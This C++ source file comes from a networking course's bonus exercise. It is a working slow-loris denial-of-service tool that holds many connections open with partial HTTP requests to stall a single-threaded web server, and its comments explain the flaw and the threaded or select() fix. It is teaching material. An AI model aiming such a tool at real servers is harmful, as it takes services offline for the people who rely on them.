// crash_webserver.cpp - BONUS: a load/"slow-loris" script that makes the
// single-threaded daytime/web server (Tutorials 1 and 5) stop serving real users.
//
// AUTHORISED USE ONLY: run this against YOUR OWN server on localhost for the
// assignment's bonus task. Do not point it at any machine you do not own.
//
// Why it works
// ------------
// web_server.cpp (Tutorial 5) serves ONE client at a time and, for each client,
// waits up to 5 seconds in read_head() for the request to finish. If we open many
// connections and send a partial request that never ends with a blank line, the
// server spends ~5 seconds blocked on each one, one after another. While it is
// stuck, every normal browser request is denied (connection refused once the
// listen backlog fills, or a very long wait). That is a denial of service: the
// server is "down" without crashing the process.
//
// The fix is exactly what the manual teaches next: the threaded server (10.1.4)
// or the select() server (Tutorial 9) handle each slow client independently.
//
// Usage:  crash_webserver HOST PORT [CONNECTIONS]
//   e.g.  crash_webserver 127.0.0.1 8080 50
#include <chrono>
#include <iostream>
#include <string>
#include <thread>
#include <vector>
#include "net.hpp"

int main(int argc, char** argv) {
  const char* host = (argc > 1) ? argv[1] : "127.0.0.1";
  const char* port = (argc > 2) ? argv[2] : "8080";
  int conns = (argc > 3) ? std::atoi(argv[3]) : 50;

  try {
    net::Runtime runtime;
    std::vector<net::Socket> held;
    held.reserve(conns);

    std::cout << "Opening " << conns << " slow connections to "
              << host << ":" << port << " ...\n";

    for (int i = 0; i < conns; ++i) {
      try {
        net::Socket s = net::tcp_connect(host, port);
        // send only the first bytes of a request, never the ending blank line
        const char* partial = "GET / HTTP/1.0\r\n";
        net::send_all(s.get(), partial, std::strlen(partial));
        held.push_back(std::move(s));  // keep it open and incomplete
        std::cout << "  held connection " << (i + 1) << "\n";
      } catch (const std::exception& e) {
        std::cout << "  connect " << (i + 1) << " refused: " << e.what() << "\n";
      }
      std::this_thread::sleep_for(std::chrono::milliseconds(50));
    }

    std::cout << "Holding " << held.size()
              << " connections. Now try http://" << host << ":" << port
              << "/ in a browser - it will hang or be refused.\n"
              << "Press Enter to release and exit.\n";
    std::string dummy;
    std::getline(std::cin, dummy);
  } catch (const std::exception& e) {
    std::cerr << "Error: " << e.what() << "\n";
    return 1;
  }
  return 0;
}
